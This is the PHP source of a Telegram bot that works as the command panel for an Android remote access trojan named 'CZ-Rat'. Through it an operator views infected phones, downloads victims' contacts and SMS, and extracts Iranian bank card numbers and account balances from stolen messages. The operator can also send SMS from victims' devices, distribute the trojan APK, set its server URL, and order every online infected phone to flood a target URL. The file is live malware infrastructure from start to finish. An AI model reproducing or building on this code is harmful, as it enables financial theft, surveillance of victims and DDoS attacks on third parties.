<?php
require_once "config.php";

function sendMessage($chat_id, $text, $reply_markup = null) {
    $data = ["chat_id" => $chat_id,"text" => $text,"parse_mode" => "HTML"];
    if ($reply_markup) $data["reply_markup"] = json_encode($reply_markup);
    $ch = curl_init(API . "sendMessage");
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($ch);
    curl_close($ch);
    return json_decode($res, true);
}
function bot($method, $data = [])
{
    $ch = curl_init(API . $method);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    $res = curl_exec($ch);
    curl_close($ch);

    return json_decode($res, true);
}
function editMessageText($chat_id, $message_id, $text, $reply_markup = null) {
    $data = ["chat_id" => $chat_id,"message_id" => $message_id,"text" => $text,"parse_mode" => "HTML"];
    if ($reply_markup !== null) {$data["reply_markup"] = json_encode($reply_markup);}
    $ch = curl_init(API . "editMessageText");
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($ch);
    curl_close($ch);
    return json_decode($res, true);
}
function sendDocument($chat_id, $file, $caption = "", $parse_mode = "HTML")
{
    $postFields = ["chat_id"=>$chat_id,"caption"=>$caption,"parse_mode"=>$parse_mode,];
    if (file_exists($file)) {$postFields["document"] = new CURLFile(realpath($file));
    } else {$postFields["document"] = $file;}

    $ch = curl_init(API."sendDocument");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postFields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);
    return json_decode($result, true);
}
function answerCallbackQuery($callback_query_id, $text = "", $show_alert = false) {
    $data = ["callback_query_id" => $callback_query_id,"text" => $text,"show_alert" => $show_alert];
    $ch = curl_init(API . "answerCallbackQuery");
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}
function isHttpUrl($value)
{
    if (!filter_var($value, FILTER_VALIDATE_URL)) {return false;}
    $scheme = parse_url($value, PHP_URL_SCHEME);
    return in_array(strtolower($scheme), ['http', 'https']);
}
function isValidPhoneNumber($ph){ return preg_match('/^09\d{9}$/', trim($ph)) === 1; }
function setCommandToUser($C, $A){
    $ch = curl_init(SERVER."SetCommand.php?androidId=".$A."&Command=".urlencode($C));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE); 
    curl_close($ch);
}
function setCommandToUsers($C){
    $dataDirs = glob(DATA_DIR . "*", GLOB_ONLYDIR);
    $AIDs = array_map('basename', $dataDirs);
    $data = json_decode(file_get_contents(DATA_DIR . "onlines.json"), true);
    $onlineAIDs = [];

    if (is_array($data)) { foreach ($data as $entry) { if (!empty($entry["androidId"])) { $onlineAIDs[] = $entry["androidId"]; } } }

    $AIDs = array_values(array_filter($AIDs, function ($id) use ($onlineAIDs) {return in_array($id, $onlineAIDs);}));
    foreach ($AIDs as $A) { setCommandToUser($C,$A); }
    return $AIDs;
}
function getIPInfo($ip) {
    if (empty($ip) || !filter_var($ip, FILTER_VALIDATE_IP)) {return ["city"=>"Unknown","org"=>"Unknown","country"=>"Unknown","isp"=>"Unknown"];}

    $url = "http://ip-api.com/json/" . urlencode($ip) . "?fields=status,city,org,country,isp,query";

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 5);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_USERAGENT, "CZ-Rat-Panel/1.0");
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($http_code !== 200 || empty($response)) {return ["city"=>"Unknown","org"=>"Unknown","country"=>"Unknown","isp"=>"Unknown"];}
    $data = json_decode($response, true);
    if (isset($data['status']) && $data['status'] === 'success') {return ["city"=>$data['city']??"Unknown","org"=>$data['org']??$data['isp']??"Unknown","country"=>$data['country']??"Unknown","isp"=>$data['isp']??"Unknown"];}
    return ["city" => "Unknown","org" => "Unknown","country" => "Unknown","isp" => "Unknown"];
}
function readTxtFile(string $filePath): string
{
    if (!file_exists($filePath)) { throw new Exception("File not found: {$filePath}"); }
    $content = file_get_contents($filePath);
    if ($content === false) { throw new Exception("Unable to read file: {$filePath}"); }
    return $content;
}
function extractCardNumbers($filePath) {
    if (!file_exists($filePath)) { return "❌ File Not Fond!"; }
    $content = file_get_contents($filePath);
    if ($content === false) { return "❌ Not Can Read File!!"; }

    $banks = ["603799" => "بانک ملی","589210" => "بانک سپه","627961" => "بانک سامان","627760" => "بانک سامان","621986" => "بانک سامان","639346" => "بانک سینا","627488" => "بانک کارآفرین","502229" => "بانک پاسارگاد","585947" => "بانک خاورمیانه","603769" => "بانک مهر اقتصاد","505426" => "بانک دی","505801" => "کوثر","636795" => "بانک مرکزی","627381" => "بانک انصار","505416" => "بانک گردشگری","636214" => "بانک تات","627884" => "بانک پارسیان","622106" => "بانک پارسیان","639347" => "بانک پاسارگاد","502387" => "بانک رفاه","627412" => "بانک اقتصاد نوین","636793" => "بانک ملی","585983" => "بانک تجارت","627353" => "بانک تجارت","585947" => "بانک خاورمیانه","603770" => "بانک مهر","627484" => "بانک کارآفرین","622179" => "بانک مهر اقتصاد","621453" => "بانک مشترک ایران و ونزوئلا",];

    preg_match_all('/\b(\d{16})\b/', $content, $matches);
    $allCards = array_unique($matches[1]);

    $result = [];
    $validCards = [];

    foreach ($allCards as $card) {
        $prefix6 = substr($card, 0, 6);
        $prefix4 = substr($card, 0, 4);

        $bankName = null;

        if (isset($banks[$prefix6])) {
            $bankName = $banks[$prefix6];
        } elseif (isset($banks[$prefix4 . '00'])) {
            $bankName = $banks[$prefix4 . '00'];
        }

        if ($bankName) {
            $validCards[] = ['card' => $card,'bank' => $bankName];
        }
    }
    $grouped = [];
    foreach ($validCards as $item) { $grouped[$item['bank']][] = $item['card']; }

    if (empty($grouped)) { return "هیچ شماره کارت معتبری در پیامک‌ها یافت نشد."; }

    $output = "🪪 **شماره کارت‌های استخراج شده**\n\n";

    $order = ["بانک ملت", "بانک صادرات", "بانک ملی", "بانک پاسارگاد", "بانک سامان", "بانک تجارت", "بانک پارسیان"];

    foreach ($order as $bank) {
        if (isset($grouped[$bank])) {
            $output .= "**$bank** :\n";
            foreach ($grouped[$bank] as $card) { $output .= "• `$card`\n"; }
            $output .= "\n";
        }
    }

    foreach ($grouped as $bank => $cards) {
        if (!in_array($bank, $order)) {
            $output .= "**$bank** :\n";
            foreach ($cards as $card) { $output .= "• `$card`\n"; }
            $output .= "\n";
        }
    }

    return $output;
}
function extractBalances($filePath) {
    if (!file_exists($filePath)) { return "❌ File Not Fond!"; }
    $content = file_get_contents($filePath);
    if ($content === false) { return "❌ Not Can Read File!!"; }

    $lines = explode("\n", $content);
    $balances = [];

    foreach ($lines as $line) {
        $line = trim($line);
        $patterns = [ '/باق[یی]مانده\s*[:\-]?\s*([\d,]+)/ui','/مانده\s*حساب\s*[:\-]?\s*([\d,]+)/ui','/موجودی\s*[:\-]?\s*([\d,]+)/ui','/موجودی\s*حساب\s*[:\-]?\s*([\d,]+)/ui','/Balance\s*[:\-]?\s*([\d,]+)/i',];

        foreach ($patterns as $pattern) {
            if (preg_match($pattern, $line, $matches)) {
                $amount = $matches[1];
                $cleanAmount = (int) str_replace(',', '', $amount);
                
                $formatted = number_format($cleanAmount);
                $balances[] = ['raw' => $amount,'formatted' => $formatted,'line' => $line];
                break;
            }
        }
    }

    $uniqueBalances = [];
    foreach ($balances as $b) {
        $key = $b['raw'];
        if (!isset($uniqueBalances[$key])) { $uniqueBalances[$key] = $b; }
    }

    if (empty($uniqueBalances)) { return "❌ هیچ موجودی حسابی در پیامک‌ها یافت نشد."; }

    $output = "💰 **باقیمانده حساب‌ها**\n\n";
    foreach ($uniqueBalances as $item) {$output .= "باقیمانده :\nحساب : " . $item['formatted'] . " تومان\n=============\n";}

    return $output;
}
function extractMobileNumbersFromTxt($file)
{
    if (!file_exists($file)) {
        return [];
    }

    $numbers = [];
    $lines = file($file, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);

    // الگوهای اختصاصی اپراتورها
    $patterns = [
        // همراه اول
        '/مشترک\s+گرامی\s+شماره[:\s]+((?:98|0)?9\d{9}|9\d{9})/u',
        '/مشترک\s+گرامی\s+شماره\s+((?:98|0)?9\d{9}|9\d{9})/u',
        '/مشترک\s+گرامی\s+((?:98|0)?9\d{9}|9\d{9})/u',
        '/کاربر\s+گرامی\s+((?:98|0)?9\d{9}|9\d{9})/u',
        '/همراه\s+گرامی،?\s+شماره\s+((?:98|0)?9\d{9}|9\d{9})\s+در\s+تاریخ/u',
        '/https?:\/\/pay\.setareyek\.ir\/[^\/]+\/((?:98|0)?9\d{9}|9\d{9})/u',

        // ایرانسل
        '/شماره(?:\s+تلفن)?[:\s]+((?:98|0)?9\d{9}|9\d{9})/u',
        '/سیم.?کارت(?:\s+با)?\s+شماره[:\s]+((?:98|0)?9\d{9}|9\d{9})/u',
        '/خط(?:\s+شما)?[:\s]+((?:98|0)?9\d{9}|9\d{9})/u',

        // رایتل
        '/شماره(?:\s+رایتل)?[:\s]+((?:98|0)?9\d{9}|9\d{9})/u',
    ];

    // الگوی عمومی شماره موبایل
    $generalPattern = '/(?<!\d)(?:98|0)?9\d{9}(?!\d)|(?<!\d)9\d{9}(?!\d)/';

    foreach ($lines as $line) {

        $found = false;

        // ابتدا الگوهای اختصاصی
        foreach ($patterns as $pattern) {
            if (preg_match_all($pattern, $line, $matches)) {
                foreach ($matches[1] as $num) {
                    $numbers[] = normalize($num);
                    $found = true;
                }
            }
        }

        // اگر پیدا نشد، کل خط را جستجو کن
        if (!$found && preg_match_all($generalPattern, $line, $matches)) {
            foreach ($matches[0] as $num) {
                $numbers[] = normalize($num);
            }
        }
    }

    return array_values(array_unique(array_filter($numbers)));

    // تابع داخلی نرمال‌سازی
    function normalize($num)
    {
        $num = preg_replace('/\D/', '', $num);

        if (preg_match('/^98(9\d{9})$/', $num, $m))
            return '0' . $m[1];

        if (preg_match('/^9\d{9}$/', $num))
            return '0' . $num;

        if (preg_match('/^09\d{9}$/', $num))
            return $num;

        return null;
    }
}

$update = json_decode(file_get_contents("php://input"), true);
if (isset($update["message"])) {
    $message = $update["message"];
    $chat_id = $message["chat"]["id"];
    $text = $message["text"] ?? "";
    $user_first_name = $message["from"]["first_name"] ?? "NOBODI:|";
    if ($chat_id != PARENT_CHAT_ID) {sendMessage($chat_id, "⛔️ Fouk You 🫤\nCall to my programmer for get source.\n\n@CZ_Rat_News");return;}

    $text = str_replace(IDBOT, "", $text);$text = trim($text);
    bot("setMyCommands", ["commands" => json_encode([["command" => "start","description" => "panel bot"]]),"scope" => json_encode(["type" => "chat","chat_id" => $chat_id])]);
    
    if ($text === "/start") {
        $keyboard = [
            "inline_keyboard" => [
                [["text" => "📊 Request All", "callback_data" => "start_btn1"], ["text" => "👥 Online Users", "callback_data" => "start_btn2"]],
                [["text" => "🐀 Rat Panel", "callback_data" => "start_btn3"], ["text" => "⚡ Ddos", "callback_data" => "start_btn4"]],
                [["text" => "👨‍💻 Creator", "callback_data" => "start_btn5", "style" => "success"]]
            ]
        ];
        $msg = "👋 Hi to panel CZ-Rat Mr <b>{$user_first_name}</b>\n\n✅status: Active\n🔌port: ".PARENT_CHAT_ID."\n\n👨‍💻Developer : @root_Sina\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>";
        sendMessage($chat_id, $msg, $keyboard);
    }
    elseif (strpos($text, "/login_") === 0) {
        $username = substr($text, 7);
        $info_file = DATA_DIR . $username . "/info.txt";

        if (!file_exists($info_file)) { sendMessage($chat_id, "❌ User <b>{$username}</b> NotFond!");return;}

        $user_info = file_get_contents($info_file);
        $data = [];
        foreach (explode("\n", $user_info) as $line) {
            $line = trim($line);
            if (strpos($line, ':') !== false) { list($key, $value) = explode(':', $line, 2); $data[trim($key)] = trim($value);}
        }
        $last_seen = "NotFond";
        $onlines_file = DATA_DIR . "onlines.json";
        if (file_exists($onlines_file)) {
            $onlines = json_decode(file_get_contents($onlines_file), true);
            if (is_array($onlines)) { foreach ($onlines as $user) { if (isset($user['androidId']) && $user['androidId'] === $username) { if (isset($user['last_seen'])) { $last_seen = date("Y-m-d H:i:s", $user['last_seen']); } break; } } }
        }

        $user_ip = $data['Global IP'] ?? "Unknown";
        $ip_info = getIPInfo($user_ip);

        $msg = "📱 <b> User Info</b>\n\n🖥 Model : <b>" . ($data['Model'] ?? "Unknown") . "</b>\n🆔 Android ID : <b>{$username}</b>\n\n🌍IP ".$user_ip."\n🌐 Network : <b>" . htmlspecialchars($ip_info['org']) . "</b>\n🏙 City : <b>" . $ip_info['city'] . "</b>\n🌍 Country : <b>" . $ip_info['country'] . "</b>\n📅 Install Time : <b>" . ($data['Registered at'] ?? "Unknown") . "</b>\n⏰ Last Seen : <b>{$last_seen}</b>\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>";
        $keyboard = [
            "inline_keyboard" => [
                [
                    ["text" => "📇 Get Contacts", "callback_data" => "login_btnGETCONTACTS_" . $username],
                    ["text" => "🆕 New Contacts", "callback_data" => "login_btnNEWCONTACT_" . $username]
                ],
                [
                    ["text" => "📨 All SMS", "callback_data" => "login_btnGETSMS_" . $username],
                    ["text" => "✉️ Send SMS", "callback_data" => "login_btnSENDSMS_" . $username]
                ],
                [
                    ["text" => "📩 Last SMS", "callback_data" => "login_btnLASTSMS_" . $username],
                    ["text" => "🗑 Del SMS", "callback_data" => "login_btnDELSMS_" . $username]
                ],
                [
                    ["text" => "💰 Balance", "callback_data" => "login_btnBALANCE_" . $username],
                    ["text" => "📱 App List", "callback_data" => "login_btnALLAPP_" . $username]
                ],
                [
                    ["text" => "💳 Get Card", "callback_data" => "login_btnGETCARD_" . $username],
                    ["text" => "📞 Get Number", "callback_data" => "login_btnGETNUMBER_" . $username]
                ],
                [
                    ["text" => "📊 All Info User", "callback_data" => "login_btnINFO_" . $username]
                ]
            ]
        ];

        sendMessage($chat_id, $msg, $keyboard);
}

    if (file_exists("chash_NewURL.txt")) {
        $target_message_id = file_get_contents("chash_NewURL.txt");
        if (isset($message["reply_to_message"]["message_id"]) && $message["reply_to_message"]["message_id"] == $target_message_id) {
            $newurl = $text;
            if (isHttpUrl($newurl)){
                $newUrl = trim($text ?? "NotFondLink!!!!!!");
                file_put_contents(DATA_DIR . "url.txt",$newUrl);
                unlink("chash_NewURL.txt");
                sendMessage($chat_id,"New Url :\n".$newurl."\nis Set to rat!");
            } else {sendMessage($chat_id,"This URL is not acceptable.");}
        }
    }
    if (file_exists("chash_Ddos.txt")) {
        $target_message_id = file_get_contents("chash_Ddos.txt");
        if (isset($message["reply_to_message"]["message_id"]) && $message["reply_to_message"]["message_id"] == $target_message_id) {
            $ddosurl = $text;
            if (isHttpUrl($ddosurl)){
                $ddosurl = trim($text ?? "NotFondLink!!!!!!");
                $AIDs = setCommandToUsers("REQUEST ".$ddosurl." 100");
                $UsersAttack = "~/ ";
                foreach ($AIDs as $entry) {{$UsersAttack .= $entry." :-:\n~/ ";}}

                unlink("chash_Ddos.txt");
                sendMessage($chat_id,"Attack to Url :\n".$ddosurl."\nis start!\n\nUsers:\n".$UsersAttack);
            } else {sendMessage($chat_id,"This URL is not acceptable.");}
        }
    }
    if (file_exists("chash_SendSMSp1.txt")) {
        $target_message_id = file_get_contents("chash_SendSMSp1.txt");
        if (isset($message["reply_to_message"]["message_id"]) && $message["reply_to_message"]["message_id"] == $target_message_id) {
            $ph  = $text;
            if (isValidPhoneNumber($ph)){
                $ph = trim($ph ?? "NotFondPhone!!!!!!");
                file_put_contents("chash_SendSMSp1.txt",$ph);
                $NNN = sendMessage($chat_id,"🤭Ok\n<b>Replay and Type Text for send to ".$ph."</b>\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>");
                $new_message_id = $NNN["result"]["message_id"];
                file_put_contents("chash_SendSMSp2.txt",$new_message_id);
            } else {sendMessage($chat_id,"❌ This phone number is not acceptable!!");}
        }
    }
    if (file_exists("chash_SendSMSp2.txt")) {
        $target_message_id = file_get_contents("chash_SendSMSp2.txt");
        if (isset($message["reply_to_message"]["message_id"]) && $message["reply_to_message"]["message_id"] == $target_message_id) {
            $ph = file_get_contents("chash_SendSMSp1.txt");
            $ID = file_get_contents("chash_SendSMSp0.txt");
            if (isValidPhoneNumber($ph)){
                $text = trim($text ?? "NotFondText!!!!!!");
                if (empty($ph) || empty($ID) || empty($text)) {sendMessage($chat_id, "❌ خطا: اطلاعات ناقص است.");return;}
                setCommandToUser("SENDSMS ".$ph." ".$text,$ID);
                sendMessage($chat_id,"🤭Ok\ntext:\n".$text."\nsend to <b>".$ph."</b>\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>");
                unlink("chash_SendSMSp0.txt");
                unlink("chash_SendSMSp1.txt");
                unlink("chash_SendSMSp2.txt");
            } else {sendMessage($chat_id,"This URL is not acceptable.");}
        }
    }
}
// ==================== مدیریت دکمه‌های شیشه‌ای (Callback) ====================
elseif (isset($update["callback_query"])) {
    $callback = $update["callback_query"];
    $data = $callback["data"];
    $chat_id = $callback["message"]["chat"]["id"];
    $callback_id = $callback["id"];
    $message_id = $callback["message"]["message_id"];
    if ($chat_id != PARENT_CHAT_ID) {sendMessage($chat_id, "⛔️ Fouk You 🫤\nCall to my programmer for get source.\n\n@CZ_Rat_News");return;}

    answerCallbackQuery($callback_id);

    if (strpos($data, "login_btn") === 0) {
        $data = str_replace("login_btn", "", $data);$data = trim($data);
        [$B, $ID] = explode("_", $data, 2);
        if ($B == "GETCONTACTS"){ 
            $file = "./data/$ID/Contacts-$ID.txt";
            if (file_exists($file)) {sendDocument($chat_id, $file, "✅ All Contacts User : $ID\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>");}
            else {sendMessage($chat_id, "❌ File Not Fond!!\nID: $ID");}
        }
        elseif ($B == "NEWCONTACT"){ sendMessage($chat_id, "به زودی فعال میشود!"); }
        elseif ($B == "GETSMS"){
            $file = "./data/$ID/Sms-$ID.txt";
            if (file_exists($file)) {sendDocument($chat_id, $file, "✅ All Sms User : $ID\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>");}
            else {sendMessage($chat_id, "❌ File Not Fond!!\nID: $ID");}
        }
        elseif ($B == "SENDSMS"){
            $NNN = sendMessage($chat_id, "🤭<b>Replay and type phone for send sms</b>🤭\nformat : <code>09123456789</code>\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
            $new_message_id = $NNN["result"]["message_id"];
            file_put_contents("chash_SendSMSp1.txt",$new_message_id);
            file_put_contents("chash_SendSMSp0.txt",$ID);
        }
        elseif ($B == "LASTSMS"){
            $LASTSMS_text = readTxtFile("./data/$ID/NewSms-$ID.txt");
            sendMessage($chat_id, $LASTSMS_text."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
        }
        elseif ($B == "DELSMS"){ sendMessage($chat_id, "به زودی فعال میشود!"); }
        elseif ($B == "BALANCE"){
            $result = extractBalances("./data/$ID/Sms-$ID.txt");
            sendMessage($chat_id, $result."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
        }
        elseif ($B == "ALLAPP"){
            $AppList_text = readTxtFile("./data/$ID/AppList.txt");
            sendMessage($chat_id, $AppList_text."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
            }
        elseif ($B == "GETCARD"){
            $result = extractCardNumbers("./data/$ID/Sms-$ID.txt");
            sendMessage($chat_id, $result."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
        }
        elseif ($B == "GETNUMBER"){ 
            $phs = extractMobileNumbersFromTxt;
            sendMessage($chat_id, $phs."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
        }
        elseif ($B == "INFO"){
            $Info_text = readTxtFile("./data/$ID/info.txt");
            sendMessage($chat_id, $Info_text."\n\n<a href='".(HOW_ME ?? "#")."'>🔗 HowME - CZ*Rat</a>");
        }
        else{
            sendMessage($chat_id, "NotFondComment!! :|");
        }
    }
    elseif (strpos($data, "start_btn") === 0) {
        if ($data === "start_btn1") {
            $keyboard = [ "inline_keyboard" => [
                [["text" => "🏦All Bank Info", "callback_data"=>"balances"],["text" => "📞 All Numbers", "callback_data"=>"numbers"]],
                [["text" => "🔙 Back", "callback_data"=>"back_start", "style"=>"danger"]]
            ]];
            editMessageText($chat_id,$message_id,"Panel requests",$keyboard);
        }
        elseif ($data === "start_btn2") {
            $data = json_decode(file_get_contents(DATA_DIR . "onlines.json"), true);
            $UsersOnline = "";
            foreach ($data as $entry) {if (!empty($entry["androidId"])) {$UsersOnline .= "👤 /login_".$entry["androidId"] . "\n";}}
            if ($UsersOnline == ""){$UsersOnline = "❌ No User Online";}
            $msg = "👥 Online Users : \n\n{$UsersOnline}";
            $keyboard = ["inline_keyboard" => [[["text" => "👨‍💻 Creator", "callback_data" => "start_btn5", "style" =>  "success"]]]];
            sendMessage($chat_id, $msg, $keyboard);
        }
        elseif ($data === "start_btn3") {
            $keyboard = [
                "inline_keyboard" => [
                    [["text" => "📥 Get Apk", "callback_data"=>"get_apk"]],
                    [["text" => "🔗 Set Url", "callback_data"=>"seturl"],["text" => "🔍 Get Url", "callback_data"=>"geturl"]],
                    [["text" => "🔙 Back", "callback_data"=>"back_start", "style"=>"danger"]]
                ]];
            editMessageText($chat_id,$message_id,"Rat Panel",$keyboard);
        }
        elseif ($data === "start_btn4") {
            $keyboard = ["inline_keyboard" => [[["text" => "🔙 Back", "callback_data"=>"back_start", "style"=>"danger"]]]];
            $NNN = sendMessage($chat_id,"⚡<b>Привет, брат!</b>\n\n⚠️<code>Этот раздел посвящен DDoS-атакам на серверы.\nЭта атака очень опасна и угрожает всем.\nЛюбое неэтичное использование — ваша ответственность.</code>⚠️\n\nДля осуществления атаки отправьте ссылку следующим образом:\n\n<code>https://ip:port</code>\n\n\nЗатем на этот IP-адрес отправляется серия запросов от пользователей Rat.",$keyboard);
            $new_message_id = $NNN["result"]["message_id"];
            file_put_contents("chash_Ddos.txt",$new_message_id);
        }
        else{sendMessage($chat_id, "👨‍💻 @".DEVELOPER);}
    }
    elseif (strpos($data, "back_") === 0) {
        if ($data === "back_start") {
            $keyboard = ["inline_keyboard" => [[["text" => "📊 Request All", "callback_data" => "start_btn1"],["text" => "👥 Online Users", "callback_data" => "start_btn2"]],[["text" => "🐀 Rat Panel", "callback_data" => "start_btn3"],["text" => "⚡ Ddos", "callback_data" => "start_btn4"]],[["text" => "👨‍💻 Creator", "callback_data" => "start_btn5", "style" =>  "success"]]]];
            $msg = "🏠 <b>Main Menu - CZ-Rat</b>\n\n✅ Status: <b>Active</b>\n🔌 Port: <b>".PARENT_CHAT_ID."</b>\n\n👨‍💻 Developer : @root_Sina\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>";
            editMessageText($chat_id,$message_id,$msg,$keyboard);
        }
    }
    elseif ($data === "balances") {}
    elseif ($data === "numbers") {}
    elseif ($data === "get_apk") {sendDocument($chat_id,"cz-rat.apk","📥 <b>Ваш RAT-файл готов.</b>\nИспользуйте его правильно.");}
    elseif ($data === "seturl") {
        $keyboard = ["inline_keyboard" => [[["text" => "🔙 Back", "callback_data"=>"back_start", "style"=>"danger"]]]];
        $NNN = sendMessage($chat_id,"🔗 <b>Set New URL</b>\nReply to this message and include your link\n\n✅ Acceptable formats:\n<code>http://site.com</code>\n<code>https://site.com</code>\n\n-> start on http or https",$keyboard);
        $new_message_id = $NNN["result"]["message_id"];
        file_put_contents("chash_NewURL.txt",$new_message_id);
    }
    elseif ($data === "geturl") {
        $url = file_exists(DATA_DIR . "url.txt")? trim(file_get_contents(DATA_DIR . "url.txt")): "N/A";
        $msg = "🌐 <b>Current URL</b> :\n\n{$url}";
        $keyboard = ["inline_keyboard" => [
                [["text" => "🔄 Set New Url", "callback_data"=>"seturl"]],
                [["text" => "🔙 Back", "callback_data"=>"back_start", "style"=>"danger"]]]];
        sendMessage($chat_id, $msg, $keyboard);

    }
}


echo "404!";



// primary	🔵 
// success	🟢 
// danger	🔴